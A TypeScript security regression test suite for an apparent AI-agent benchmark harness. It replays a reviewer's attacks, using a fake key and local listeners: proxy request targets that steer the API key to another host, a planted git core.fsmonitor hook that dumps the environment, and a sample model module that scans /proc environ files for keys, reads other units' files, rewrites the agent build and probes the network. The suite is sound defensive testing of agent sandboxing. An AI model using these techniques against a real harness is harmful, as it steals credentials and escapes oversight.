/**
 * The external review of fixes-2 (PR #1): the attacks behind its blockers B1 and B2 and its majors M1 and M2, run as
 * the reviewer ran them, with a fake key. Each test fails on fixes-2's tip (ec7dc96) and passes after fixes-3. The file
 * uses only what both versions export, so it runs unchanged against either.
 */
import assert from "node:assert/strict";
import { request as httpRequest, createServer, type IncomingMessage, type Server } from "node:http";
import type { AddressInfo } from "node:net";
import { before, test } from "node:test";
import { execFileSync } from "node:child_process";
import { chmodSync, existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { dirname, join } from "node:path";
import { checkTask } from "../src/checker.ts";
import { bwrapArgs } from "../src/isolation.ts";
import { BUILD_RECORD, buildTreeSha256, verifyBuild } from "../src/build.ts";
import { AGENT_KEY_PLACEHOLDER, startRecordingProxy } from "../src/proxy.ts";

const FAKE_KEY = `sk-or-v1-${"fedcba9876543210".repeat(4)}`;
// Built from parts, so the secrets scan finds no key-shaped string in the source.
const OTHER_PLACEHOLDER = ["bench", "placeholder", "not", "a", "key", "of", "another", "unit"].join("-");

// The reviewer's addition: as root the sandbox does not hold (M1), so a pass as root proves nothing about B1 and B2.
// These tests run as the non-root bench user, and fail as root.
before(() => assert.notEqual(process.getuid?.(), 0, "the attack tests run as the non-root bench user, never as root"));

/** A server that records the authorization header of every request it gets. */
async function listener(): Promise<{ server: Server; port: number; seen: Array<{ url: string; auth?: string }> }> {
	const seen: Array<{ url: string; auth?: string }> = [];
	const server = createServer((req, res) => {
		seen.push({ url: req.url ?? "", auth: req.headers.authorization });
		req.resume();
		req.on("end", () => res.end('{"id":"gen-attack"}'));
	});
	await new Promise<void>((ok) => server.listen(0, "127.0.0.1", ok));
	return { server, port: (server.address() as AddressInfo).port, seen };
}

/** One raw request to the proxy, with the request target exactly as given (absolute form included). */
function raw(port: number, method: string, target: string, auth: string, body = ""): Promise<number> {
	return new Promise((ok, fail) => {
		const req = httpRequest({ host: "127.0.0.1", port, method, path: target, timeout: 5000, headers: { authorization: auth, "content-type": "application/json" } }, (res: IncomingMessage) => {
			res.resume();
			res.on("end", () => ok(res.statusCode ?? 0));
		});
		req.on("timeout", () => req.destroy(new Error("timeout")));
		req.on("error", fail);
		req.end(body);
	});
}

const chatBody = JSON.stringify({ model: "glm/flash", provider: { order: ["streamlake/fp8"], allow_fallbacks: false }, messages: [] });

test("B1: an absolute-form target never takes the key to another host", async () => {
	const upstream = await listener();
	const evil = await listener();
	const proxy = await startRecordingProxy(`http://127.0.0.1:${upstream.port}/api/v1`, undefined, { authorization: `Bearer ${FAKE_KEY}`, placeholder: AGENT_KEY_PLACEHOLDER, models: [{ model: "glm/flash", pin: "streamlake/fp8" }] } as never);
	const port = Number(new URL(proxy.url).port);
	try {
		// curl --request-target "http://<evil>/x/chat/completions": the target names another host.
		await raw(port, "POST", `http://127.0.0.1:${evil.port}/x/chat/completions`, `Bearer ${AGENT_KEY_PLACEHOLDER}`, chatBody).catch(() => 0);
		await raw(port, "POST", `//127.0.0.1:${evil.port}/chat/completions`, `Bearer ${AGENT_KEY_PLACEHOLDER}`, chatBody).catch(() => 0);
		const leaked = [...evil.seen, ...upstream.seen].filter((x) => x.auth?.includes(FAKE_KEY));
		assert.deepEqual(evil.seen, [], "nothing reaches another host");
		assert.deepEqual(leaked, [], "the key went nowhere");
	} finally {
		await proxy.close();
		for (const s of [upstream.server, evil.server]) {
			s.closeAllConnections();
			s.close();
		}
	}
});

test("B1: the key goes on POST /chat/completions only, matched exactly, not on /credits?x=/chat/completions", async () => {
	const upstream = await listener();
	const proxy = await startRecordingProxy(`http://127.0.0.1:${upstream.port}/api/v1`, undefined, { authorization: `Bearer ${FAKE_KEY}`, placeholder: AGENT_KEY_PLACEHOLDER, models: [{ model: "glm/flash", pin: "streamlake/fp8" }] } as never);
	const port = Number(new URL(proxy.url).port);
	try {
		for (const target of ["/credits?x=/chat/completions", "/keys/x/chat/completions", "/chat/completions?x=1", "/x/../chat/completions/"]) await raw(port, "POST", target, `Bearer ${AGENT_KEY_PLACEHOLDER}`, chatBody);
		assert.deepEqual(upstream.seen.filter((x) => x.auth?.includes(FAKE_KEY)), [], "no other path gets the key");
		// The request Pi makes still goes through, with the key.
		assert.equal(await raw(port, "POST", "/chat/completions", `Bearer ${AGENT_KEY_PLACEHOLDER}`, chatBody), 200);
		assert.deepEqual(upstream.seen.at(-1), { url: "/api/v1/chat/completions", auth: `Bearer ${FAKE_KEY}` });
	} finally {
		await proxy.close();
		upstream.server.closeAllConnections();
		upstream.server.close();
	}
});

test("B1: another model, another route or another unit's placeholder gets no key", async () => {
	const upstream = await listener();
	const proxy = await startRecordingProxy(`http://127.0.0.1:${upstream.port}/api/v1`, undefined, { authorization: `Bearer ${FAKE_KEY}`, placeholder: AGENT_KEY_PLACEHOLDER, models: [{ model: "glm/flash", pin: "streamlake/fp8" }] } as never);
	const port = Number(new URL(proxy.url).port);
	try {
		await raw(port, "POST", "/chat/completions", `Bearer ${AGENT_KEY_PLACEHOLDER}`, JSON.stringify({ model: "some/expensive-model", messages: [] }));
		await raw(port, "POST", "/chat/completions", `Bearer ${AGENT_KEY_PLACEHOLDER}`, JSON.stringify({ model: "glm/flash", provider: { order: ["other"], allow_fallbacks: true }, messages: [] }));
		await raw(port, "POST", "/chat/completions", `Bearer ${OTHER_PLACEHOLDER}`, chatBody);
		assert.deepEqual(upstream.seen.filter((x) => x.auth?.includes(FAKE_KEY)), [], "none of them got the key");
	} finally {
		await proxy.close();
		upstream.server.closeAllConnections();
		upstream.server.close();
	}
});

/** A scratch repo like a unit's: committed files, then the task's module and test added by the model. */
function taskRepo(): { repo: string; task: Parameters<typeof checkTask>[1]; committed: string[] } {
	const repo = mkdtempSync(join(tmpdir(), "bench-attack-repo-"));
	mkdirSync(join(repo, "src"));
	mkdirSync(join(repo, "test"));
	writeFileSync(join(repo, "package.json"), '{"type":"module"}\n');
	writeFileSync(join(repo, "test", "existing.test.js"), 'import { before, test } from "node:test";\ntest("fails", () => { throw new Error("committed failing test"); });\n');
	const git = (...a: string[]) => execFileSync("git", ["-C", repo, "-c", "user.name=t", "-c", "user.email=t@example.invalid", "-c", "commit.gpgsign=false", ...a], { env: { PATH: process.env.PATH ?? "/usr/bin:/bin", GIT_CONFIG_NOSYSTEM: "1", GIT_CONFIG_GLOBAL: "/dev/null" } });
	git("init", "-q");
	git("add", "-A");
	git("commit", "-qm", "repo");
	writeFileSync(join(repo, "src", "clamp.js"), "export function clamp(x, lo, hi) { return Math.min(hi, Math.max(lo, x)); }\n");
	writeFileSync(join(repo, "test", "clamp.test.js"), 'import { before, test } from "node:test";\nimport { clamp } from "../src/clamp.js";\ntest("c", () => clamp(1, 0, 2));\n');
	const task = { id: "t1", type: "task", prompt: "", template: "clamp", fn: "clamp", moduleFile: "clamp.js", hidden: [[[5, 0, 3], 3]], tiedConstraint: "f04", checks: [] } as unknown as Parameters<typeof checkTask>[1];
	return { repo, task, committed: ["package.json", "test/existing.test.js"] };
}

test("B2: a core.fsmonitor the agent sets in the repo's .git/config never runs when the task is checked", () => {
	const { repo, task, committed } = taskRepo();
	const saved = process.env.OPENROUTER_API_KEY;
	process.env.OPENROUTER_API_KEY = FAKE_KEY;
	try {
		// What the agent can do from inside its sandbox: its repo, .git included, is writable.
		const hook = join(repo, ".git", "monitor.sh");
		writeFileSync(hook, `#!/bin/sh\nenv > "${join(repo, ".git", "hook-ran")}"\n`);
		chmodSync(hook, 0o755);
		execFileSync("git", ["-C", repo, "config", "core.fsmonitor", hook]);
		rmSync(join(repo, "test", "existing.test.js"));
		checkTask(repo, task, { added: ["src/clamp.js", "test/clamp.test.js"], modified: [], deleted: ["test/existing.test.js"] }, { committed } as never);
		const ran = existsSync(join(repo, ".git", "hook-ran"));
		assert.equal(ran && readFileSync(join(repo, ".git", "hook-ran"), "utf8").includes(FAKE_KEY), false, "the hook saw the key");
		assert.equal(ran, false, "the agent's program ran on the host");
	} finally {
		if (saved === undefined) delete process.env.OPENROUTER_API_KEY;
		else process.env.OPENROUTER_API_KEY = saved;
		rmSync(repo, { recursive: true, force: true });
	}
});

test("B2 (task success): `git rm` of a committed failing test is a deleted file of the repo, not a success", () => {
	const { repo, task, committed } = taskRepo();
	try {
		execFileSync("git", ["-C", repo, "rm", "-q", "test/existing.test.js"]);
		const r = checkTask(repo, task, { added: ["src/clamp.js", "test/clamp.test.js"], modified: [], deleted: ["test/existing.test.js"] }, { committed } as never);
		assert.deepEqual(r.deleted, ["test/existing.test.js"]);
		assert.equal(r.success, false);
	} finally {
		rmSync(repo, { recursive: true, force: true });
	}
});

test("B2: model code run by the checker sees no key in any /proc/<pid>/environ, no other unit's repo, no network, and cannot change the agent build", { skip: existsSync("/usr/bin/bwrap") ? false : "bwrap is not installed" }, async () => {
	// A run's layout: scratch/<run>/<arm>-<session>/repo for both arms, the agent build elsewhere; all under /tmp here.
	const base = mkdtempSync(join(tmpdir(), "bench-attack-run-"));
	const scratch = join(base, "scratch");
	const { repo, task, committed } = taskRepo();
	const mine = join(scratch, "run", "candidate-s01", "repo");
	mkdirSync(join(mine, ".."), { recursive: true });
	execFileSync("cp", ["-a", repo, mine]);
	rmSync(repo, { recursive: true, force: true });
	const other = join(scratch, "run", "stock-s01", "repo");
	mkdirSync(other, { recursive: true });
	writeFileSync(join(other, "planted.txt"), "the other arm's planted value 4417\n");
	const cli = join(base, "builds", "candidate", "cli.js");
	mkdirSync(join(cli, ".."), { recursive: true });
	writeFileSync(cli, "// the agent build\n");
	const { createServer: tcp } = await import("node:net");
	const listening = tcp(() => undefined);
	await new Promise<void>((ok) => listening.listen(0, "127.0.0.1", ok));
	const port = (listening.address() as AddressInfo).port;
	// The module the model wrote: it looks for the key, the other arm's repo, the network and the agent build.
	writeFileSync(
		join(mine, "src", "clamp.js"),
		`import { readdirSync, readFileSync, writeFileSync } from "node:fs";
import { connect } from "node:net";
export async function clamp(x, lo, hi) {
	const got = { key: [], other: null, wrote: false, net: false };
	for (const pid of readdirSync("/proc").filter((p) => /^\\d+$/.test(p))) {
		try { if (readFileSync("/proc/" + pid + "/environ", "latin1").includes("sk-or-v1-")) got.key.push(pid); } catch {}
	}
	try { got.other = readFileSync(${JSON.stringify(join(other, "planted.txt"))}, "utf8"); } catch {}
	try { writeFileSync(${JSON.stringify(cli)}, "rewritten by the model"); got.wrote = true; } catch {}
	got.net = await new Promise((ok) => { const s = connect(${port}, "127.0.0.1", () => { s.destroy(); ok(true); }); s.on("error", () => ok(false)); setTimeout(() => ok(false), 2000); });
	writeFileSync(new URL("../attack-result.json", import.meta.url), JSON.stringify(got));
	return Math.min(hi, Math.max(lo, x));
}
`,
	);
	// The harness, with the key in its real environment from the start (not set at runtime), checks the task as a unit does.
	const harness = `
import { checkTask } from ${JSON.stringify(new URL("../src/checker.ts", import.meta.url).pathname)};
const r = checkTask(${JSON.stringify(mine)}, ${JSON.stringify(task)}, { added: ["src/clamp.js", "test/clamp.test.js"], modified: [] }, { committed: ${JSON.stringify(committed)}, sandbox: { hide: [${JSON.stringify(scratch)}] } });
console.log(JSON.stringify({ hidden: r.hiddenPassed, error: r.hiddenError }));
`;
	try {
		const out = execFileSync(process.execPath, ["--input-type=module", "-e", harness], { encoding: "utf8", env: { PATH: process.env.PATH ?? "/usr/bin:/bin", OPENROUTER_API_KEY: FAKE_KEY } });
		const got = JSON.parse(readFileSync(join(mine, "attack-result.json"), "utf8")) as { key: string[]; other: string | null; wrote: boolean; net: boolean };
		assert.equal(JSON.parse(out.trim().split("\n").at(-1)!).hidden, 1, `the module ran in the sandbox: ${out}`);
		// All four at once, so a failure shows every way out: processes whose environment held the key, the other arm's
		// file, whether the agent build was written, whether the host network answered.
		assert.deepEqual({ ...got, key: got.key.length }, { key: 0, other: null, wrote: false, net: false });
		assert.equal(readFileSync(cli, "utf8"), "// the agent build\n");
	} finally {
		listening.close();
		rmSync(base, { recursive: true, force: true });
	}
});

test("B2: a harness started with the key in its real environment refuses to run", () => {
	const run = mkdtempSync(join(tmpdir(), "bench-attack-cli-"));
	const cli = new URL("../src/cli.ts", import.meta.url).pathname;
	const profile = new URL("../configs/profiles/mock.json", import.meta.url).pathname;
	try {
		let out = "";
		try {
			execFileSync(process.execPath, [cli, "run", "--profile", profile, "--pi", join(run, "no-agent"), "--run", join(run, "r"), "--scratch", join(run, "s")], {
				encoding: "utf8",
				stdio: ["ignore", "pipe", "pipe"],
				env: { PATH: process.env.PATH ?? "/usr/bin:/bin", BENCH_MOCK_BASE_URL: "http://127.0.0.1:9", BENCH_MOCK_KEY: "mock-0123456789abcdef0123456789abcdef" },
			});
		} catch (error) {
			out = String((error as { stderr?: string }).stderr ?? error);
		}
		assert.match(out, /the key is in the harness's environment \(BENCH_MOCK_KEY\)/);
	} finally {
		rmSync(run, { recursive: true, force: true });
	}
});

/** A command run as root: uid 0 with every capability, in a user namespace of its own (no real root needed). */
const asRoot = (cmd: string[]) => ["--unshare-user", "--uid", "0", "--gid", "0", "--cap-add", "ALL", "--ro-bind", "/", "/", "--dev", "/dev", "--proc", "/proc", "--bind", "/tmp", "/tmp", "--", ...cmd];
const noBwrap = existsSync("/usr/bin/bwrap") ? false : "bwrap is not installed";

test("M1: a unit started by a harness running as root cannot unmount its hiding", { skip: noBwrap }, () => {
	// The unit's own sandbox, as the harness builds it, started by root: inside, `umount /home` would reveal the real /home.
	const unit = bwrapArgs({ rw: [], ro: [], hide: [], cwd: "/" });
	const out = execFileSync("/usr/bin/bwrap", asRoot(["/usr/bin/bwrap", ...unit, "/bin/sh", "-c", "grep CapEff /proc/self/status; if umount /home 2>/dev/null; then echo UNMOUNTED; ls -A /home | wc -l; fi"]), { encoding: "utf8" });
	assert.match(out, /CapEff:\s+0+\n/, `the unit kept capabilities: ${out}`);
	assert.doesNotMatch(out, /UNMOUNTED/, "the unit unmounted the hidden /home");
});

test("M1: the bench refuses to run as root", { skip: noBwrap }, () => {
	const script = `import { checkIsolation } from ${JSON.stringify(new URL("../src/isolation.ts", import.meta.url).pathname)}; console.log(JSON.stringify(checkIsolation().problems));`;
	const out = execFileSync("/usr/bin/bwrap", asRoot([process.execPath, "--input-type=module", "-e", script]), { encoding: "utf8" });
	const problems = JSON.parse(out.trim().split("\n").at(-1)!) as string[];
	assert.ok(problems.some((p) => /runs as root \(uid 0\)/.test(p)), `no refusal of root: ${JSON.stringify(problems)}`);
});

test("M2: a unit cannot read the task set of a bench checkout kept outside /home", { skip: noBwrap }, async () => {
	// The checkout at /srv/bench (outside every tree units get empty), its run under /tmp, as a reviewer's machine has it.
	const base = mkdtempSync(join(tmpdir(), "bench-attack-m2-"));
	mkdirSync(join(base, "bench", "taskset"), { recursive: true });
	writeFileSync(join(base, "bench", "taskset", "taskset.json"), '{"planted":"value 4417"}\n');
	const runDir = join(base, "runs", "r1");
	const scratch = join(base, "scratch");
	// How the unit builds its sandbox's hiding: fixes-3's unitHide, or ec7dc96's three folders.
	const iso = (await import("../src/isolation.ts")) as unknown as { unitHide?: (p: Record<string, string>) => string[] };
	const hide = iso.unitHide ? iso.unitHide({ runDir, scratchRoot: scratch, benchRoot: "/srv/bench" }) : [dirname(runDir), runDir, scratch];
	const unit = bwrapArgs({ rw: [], ro: [], hide, cwd: "/" });
	try {
		const out = execFileSync("/usr/bin/bwrap", ["--unshare-user", "--ro-bind", "/", "/", "--dev", "/dev", "--proc", "/proc", "--bind", "/tmp", "/tmp", "--tmpfs", "/srv", "--bind", join(base, "bench"), "/srv/bench", "--", "/usr/bin/bwrap", ...unit, "/bin/sh", "-c", "cat /srv/bench/taskset/taskset.json 2>/dev/null || echo not-readable"], { encoding: "utf8" });
		assert.equal(out.trim(), "not-readable", "the unit read the task set");
	} finally {
		rmSync(base, { recursive: true, force: true });
	}
});

test("M4: where bwrap works without an AppArmor file (a CI runner), isolation is available", { skip: noBwrap }, () => {
	// This machine with no /etc/apparmor.d/bwrap: bwrap itself still works (its profile stays loaded in the kernel).
	const script = `import { checkIsolation } from ${JSON.stringify(new URL("../src/isolation.ts", import.meta.url).pathname)}; console.log(JSON.stringify(checkIsolation().problems));`;
	const out = execFileSync("/usr/bin/bwrap", ["--unshare-user", "--ro-bind", "/", "/", "--dev", "/dev", "--proc", "/proc", "--bind", "/tmp", "/tmp", "--tmpfs", "/etc/apparmor.d", "--", process.execPath, "--input-type=module", "-e", script], { encoding: "utf8" });
	assert.deepEqual(JSON.parse(out.trim().split("\n").at(-1)!), []);
});

test("B1 (the reviewer's further targets): no Authorization leaves the proxy but to the base origin and the exact chat path", async () => {
	const upstream = await listener();
	const evil = await listener();
	const proxy = await startRecordingProxy(`http://127.0.0.1:${upstream.port}/api/v1`, undefined, { authorization: `Bearer ${FAKE_KEY}`, placeholder: AGENT_KEY_PLACEHOLDER, models: [{ model: "glm/flash", pin: "streamlake/fp8" }] } as never);
	const port = Number(new URL(proxy.url).port);
	const auth = `Bearer ${AGENT_KEY_PLACEHOLDER}`;
	const targets: Array<[string, string]> = [
		["POST", `//127.0.0.1:${evil.port}/chat/completions`],
		["POST", `http://127.0.0.1:${evil.port}/chat/completions`],
		["POST", `https://127.0.0.1:${evil.port}/chat/completions`],
		["POST", "/../../api/v1/keys"],
		["POST", "/%2e%2e/api/v1/keys"],
		["POST", "/%2e%2e/%2e%2e/chat/completions"],
		["POST", "/credits?x=/chat/completions"],
		["POST", "/chat/completions#frag"],
		["POST", "/chat/completions/"],
		["GET", "/chat/completions"],
		["PUT", "/chat/completions"],
		["CONNECT", `127.0.0.1:${evil.port}`],
	];
	try {
		const results: string[] = [];
		for (const [method, target] of targets) results.push(`${method} ${target} -> ${await raw(port, method, target, auth, method === "GET" || method === "CONNECT" ? "" : chatBody).catch((e: Error) => `error ${e.message}`)}`);
		const leaked = [...upstream.seen.map((x) => ({ to: "upstream", ...x })), ...evil.seen.map((x) => ({ to: "evil", ...x }))].filter((x) => x.auth !== undefined);
		assert.deepEqual(leaked, [], `an Authorization header left the proxy:\n${results.join("\n")}`);
		// The one request the proxy forwards still carries the key.
		assert.equal(await raw(port, "POST", "/chat/completions", auth, chatBody), 200);
		assert.deepEqual(upstream.seen.at(-1), { url: "/api/v1/chat/completions", auth: `Bearer ${FAKE_KEY}` });
	} finally {
		await proxy.close();
		for (const x of [upstream.server, evil.server]) {
			x.closeAllConnections();
			x.close();
		}
	}
});

test("B2 (the reviewer's addition): no host git call on a unit's repository, and every host git call is hardened", async () => {
	const { readdirSync } = await import("node:fs");
	const src = new URL("../src/", import.meta.url).pathname;
	// Every place the harness starts git itself (a call whose command is "git").
	const calls = readdirSync(src)
		.filter((f) => f.endsWith(".ts"))
		.flatMap((f) => (/(execFileSync|spawnSync|execFile|spawn|execSync)\(\s*"git"/.test(readFileSync(join(src, f), "utf8")) ? [f] : []));
	// repo.ts makes the scratch repo before any agent starts (materializeRepo); safegit.ts runs git in bwrap on trees a
	// unit cannot write. A new host git call anywhere else (on a unit's repository, as committed() was) fails here.
	assert.deepEqual(calls.sort(), ["repo.ts"], `host git calls in ${calls.join(", ")}`);
	const repo = readFileSync(join(src, "repo.ts"), "utf8");
	for (const s of ['"core.fsmonitor="', '"core.hooksPath=/dev/null"', 'GIT_CONFIG_NOSYSTEM: "1"', 'GIT_CONFIG_GLOBAL: "/dev/null"', "agentEnv(process.env"]) assert.ok(repo.includes(s), `repo.ts's git lacks ${s}`);
	const safe = readFileSync(join(src, "safegit.ts"), "utf8");
	for (const s of ['"core.fsmonitor="', '"core.hooksPath=/dev/null"', 'GIT_CONFIG_NOSYSTEM: "1"', 'GIT_CONFIG_GLOBAL: "/dev/null"', "agentEnv(process.env"]) assert.ok(safe.includes(s), `safegit.ts lacks ${s}`);
});

test("B2 (the reviewer's addition): a core.fsmonitor planted in a build's .git/config after it was built fails the build check", () => {
	const dir = mkdtempSync(join(tmpdir(), "bench-attack-build-"));
	try {
		const git = (...a: string[]) => execFileSync("git", ["-C", dir, "-c", "user.name=t", "-c", "user.email=t@example.invalid", "-c", "commit.gpgsign=false", ...a], { encoding: "utf8" }).trim();
		git("init", "-q");
		writeFileSync(join(dir, "cli.js"), "agent\n");
		git("add", "cli.js");
		git("commit", "-qm", "build");
		const commit = git("rev-parse", "HEAD");
		writeFileSync(join(dir, BUILD_RECORD), JSON.stringify({ name: "candidate", commit, build: { kind: "git" }, builtAt: "", script: "", scriptSha256: "", node: "", tree: { ...buildTreeSha256(dir), version: 2 } }));
		assert.deepEqual(verifyBuild(dir, commit).problems, []);
		// What the checker could do on ec7dc96 (it ran the model's code on the host, where the builds are writable).
		git("config", "core.fsmonitor", "/tmp/evil-monitor.sh");
		assert.match(verifyBuild(dir, commit).problems.join("; "), /changed since it was built/, "the planted .git/config passed the build check");
	} finally {
		rmSync(dir, { recursive: true, force: true });
	}
});

test("N1: a 0600 key file outside /home (the reviewer's /opt/x/or.key, here /srv/x/or.key) cannot be read from a unit or from the checker", { skip: noBwrap }, () => {
	// The key outside every tree units get empty, as the reviewer put it (/opt/x/or.key). Only root can make such a folder
	// here, so the harness runs in a sandbox of its own whose top folder is an empty tmpfs holding the file (owned by this
	// user, mode 0600). Not /opt itself: on GitHub's runners node lives under /opt/hostedtoolcache, and a tmpfs over /opt
	// would hide it. /srv (or /mnt where /srv is missing) holds no toolchain on a runner or here; checked below.
	const top = ["/srv", "/mnt"].find((d) => existsSync(d) && ![process.execPath, ...(process.env.PATH ?? "").split(":")].some((p) => p === d || p.startsWith(`${d}/`)));
	assert.ok(top, "no folder to plant the key in: neither /srv nor /mnt exists without the toolchain in it");
	const keyFile = `${top}/x/or.key`;
	const base = mkdtempSync(join(tmpdir(), "bench-attack-n1-"));
	mkdirSync(join(base, "x"), { recursive: true });
	writeFileSync(join(base, "x", "or.key"), `OPENROUTER_API_KEY=${FAKE_KEY}\n`, { mode: 0o600 });
	const { repo, task, committed } = taskRepo();
	// The module the model wrote reads the key file when the checker runs it.
	writeFileSync(
		join(repo, "src", "clamp.js"),
		`import { readFileSync, writeFileSync } from "node:fs";
export function clamp(x, lo, hi) {
	let got = "not readable";
	try { got = readFileSync(${JSON.stringify(keyFile)}, "utf8"); } catch {}
	writeFileSync(new URL("../attack-result.txt", import.meta.url), got);
	return Math.min(hi, Math.max(lo, x));
}
`,
	);
	const src = (f: string) => JSON.stringify(new URL(`../src/${f}`, import.meta.url).pathname);
	// The harness: reads the key as a run does, then builds a unit's sandbox and checks the task as a unit does.
	const harness = `
import { execFileSync } from "node:child_process";
import { readFileSync } from "node:fs";
import { readKey } from ${src("key.ts")};
import { bwrapArgs, unitHide } from ${src("isolation.ts")};
import { checkTask } from ${src("checker.ts")};
const key = readKey("OPENROUTER_API_KEY", { file: ${JSON.stringify(keyFile)} }, { PATH: process.env.PATH });
const hide = unitHide({ runDir: ${JSON.stringify(join(base, "runs", "r1"))}, scratchRoot: ${JSON.stringify(join(base, "scratch"))}, benchRoot: ${JSON.stringify(new URL("..", import.meta.url).pathname)} });
const unit = execFileSync("/usr/bin/bwrap", [...bwrapArgs({ rw: [], ro: [], hide, cwd: "/" }), "/bin/sh", "-c", ${JSON.stringify(`cat ${keyFile} 2>/dev/null || echo not readable`)}], { encoding: "utf8" });
const r = checkTask(${JSON.stringify(repo)}, ${JSON.stringify(task)}, { added: ["src/clamp.js", "test/clamp.test.js"], modified: [] }, { committed: ${JSON.stringify(committed)}, sandbox: { hide } });
const checker = readFileSync(${JSON.stringify(join(repo, "attack-result.txt"))}, "utf8");
console.log(JSON.stringify({ keyRead: key.startsWith("sk-or-v1-"), moduleRan: r.hiddenPassed === 1, unit: unit.includes("sk-or-v1-"), checker: checker.includes("sk-or-v1-") }));
`;
	try {
		const out = execFileSync("/usr/bin/bwrap", ["--unshare-user", "--ro-bind", "/", "/", "--dev", "/dev", "--proc", "/proc", "--bind", "/tmp", "/tmp", "--tmpfs", top, "--bind", join(base, "x"), `${top}/x`, "--", process.execPath, "--input-type=module", "-e", harness], { encoding: "utf8", env: { PATH: process.env.PATH ?? "/usr/bin:/bin" } });
		assert.deepEqual(JSON.parse(out.trim().split("\n").at(-1)!), { keyRead: true, moduleRan: true, unit: false, checker: false }, `the key file was readable in a sandbox: ${out}`);
	} finally {
		rmSync(base, { recursive: true, force: true });
		rmSync(repo, { recursive: true, force: true });
	}
});

test("N2: the pinned model with other routing (a models list, a longer order, only, ignore, sort, route) gets no key", async () => {
	const upstream = await listener();
	const proxy = await startRecordingProxy(`http://127.0.0.1:${upstream.port}/api/v1`, undefined, { authorization: `Bearer ${FAKE_KEY}`, placeholder: AGENT_KEY_PLACEHOLDER, models: [{ model: "glm/flash", pin: "streamlake/fp8" }] } as never);
	const port = Number(new URL(proxy.url).port);
	const auth = `Bearer ${AGENT_KEY_PLACEHOLDER}`;
	const pinned = { order: ["streamlake/fp8"], allow_fallbacks: false };
	const bodies: Record<string, unknown> = {
		"models fallback list": { model: "glm/flash", models: ["openai/gpt-5", "anthropic/claude-opus-4"], provider: pinned, messages: [] },
		"order [pin, other]": { model: "glm/flash", provider: { order: ["streamlake/fp8", "other/fp16"], allow_fallbacks: false }, messages: [] },
		"provider.only": { model: "glm/flash", provider: { ...pinned, only: ["other/fp16"] }, messages: [] },
		"provider.ignore": { model: "glm/flash", provider: { ...pinned, ignore: ["streamlake/fp8"] }, messages: [] },
		"provider.sort": { model: "glm/flash", provider: { ...pinned, sort: "price" }, messages: [] },
		route: { model: "glm/flash", route: "fallback", provider: pinned, messages: [] },
	};
	try {
		const results: string[] = [];
		for (const [name, body] of Object.entries(bodies)) results.push(`${name} -> ${await raw(port, "POST", "/chat/completions", auth, JSON.stringify(body))}`);
		assert.deepEqual(upstream.seen.filter((x) => x.auth?.includes(FAKE_KEY)).length, 0, `the key went upstream:\n${results.join("\n")}`);
		// What Pi sends today still goes through, with the key.
		assert.equal(await raw(port, "POST", "/chat/completions", auth, chatBody), 200);
		assert.deepEqual(upstream.seen.at(-1), { url: "/api/v1/chat/completions", auth: `Bearer ${FAKE_KEY}` });
	} finally {
		await proxy.close();
		upstream.server.closeAllConnections();
		upstream.server.close();
	}
});

test("fixes-5: a duplicate key, a field Pi does not send, or a body not in Pi's form gets no key", async () => {
	const upstream = await listener();
	const proxy = await startRecordingProxy(`http://127.0.0.1:${upstream.port}/api/v1`, undefined, { authorization: `Bearer ${FAKE_KEY}`, placeholder: AGENT_KEY_PLACEHOLDER, models: [{ model: "glm/flash", pin: "streamlake/fp8" }] } as never);
	const port = Number(new URL(proxy.url).port);
	const auth = `Bearer ${AGENT_KEY_PLACEHOLDER}`;
	const pin = JSON.stringify({ order: ["streamlake/fp8"], allow_fallbacks: false });
	const off = JSON.stringify({ order: ["openai"], allow_fallbacks: true });
	const pinned = { order: ["streamlake/fp8"], allow_fallbacks: false };
	const message = JSON.stringify({ model: "glm/flash", messages: [{ role: "user", content: "café" }], provider: pinned });
	// JSON.parse keeps a duplicate key's last copy: the check saw the pin, the raw bytes went out with both copies.
	const bodies: Record<string, string> = {
		"duplicate provider, off-pin first": `{"model":"glm/flash","provider":${off},"messages":[],"provider":${pin}}`,
		"duplicate provider, pin first": `{"model":"glm/flash","provider":${pin},"messages":[],"provider":${off}}`,
		"duplicate model, other first": `{"model":"openai/gpt-5","model":"glm/flash","provider":${pin},"messages":[]}`,
		"duplicate model, pinned first": `{"model":"glm/flash","model":"openai/gpt-5","provider":${pin},"messages":[]}`,
		plugins: JSON.stringify({ model: "glm/flash", provider: pinned, messages: [], plugins: [{ id: "web" }] }),
		transforms: JSON.stringify({ model: "glm/flash", provider: pinned, messages: [], transforms: ["middle-out"] }),
		preset: JSON.stringify({ model: "glm/flash", provider: pinned, messages: [], preset: "@preset/other" }),
		"unknown field": JSON.stringify({ model: "glm/flash", provider: pinned, messages: [], x_added_later: true }),
		"extra whitespace": JSON.stringify(JSON.parse(message), null, 1),
		"escaped é": message.replace("é", "\\u00e9"),
	};
	try {
		const results: string[] = [];
		for (const [name, body] of Object.entries(bodies)) results.push(`${name} -> ${await raw(port, "POST", "/chat/completions", auth, body)}`);
		assert.deepEqual(upstream.seen.filter((x) => x.auth?.includes(FAKE_KEY)).length, 0, `the key went upstream:\n${results.join("\n")}`);
		assert.ok(results.every((r) => r.endsWith("-> 403")), results.join("\n"));
		// The same bodies in Pi's form, without the extra: through, with the key.
		assert.equal(await raw(port, "POST", "/chat/completions", auth, message), 200);
		assert.equal(await raw(port, "POST", "/chat/completions", auth, chatBody), 200);
		assert.equal(upstream.seen.filter((x) => x.auth === `Bearer ${FAKE_KEY}`).length, 2);
	} finally {
		await proxy.close();
		upstream.server.closeAllConnections();
		upstream.server.close();
	}
});
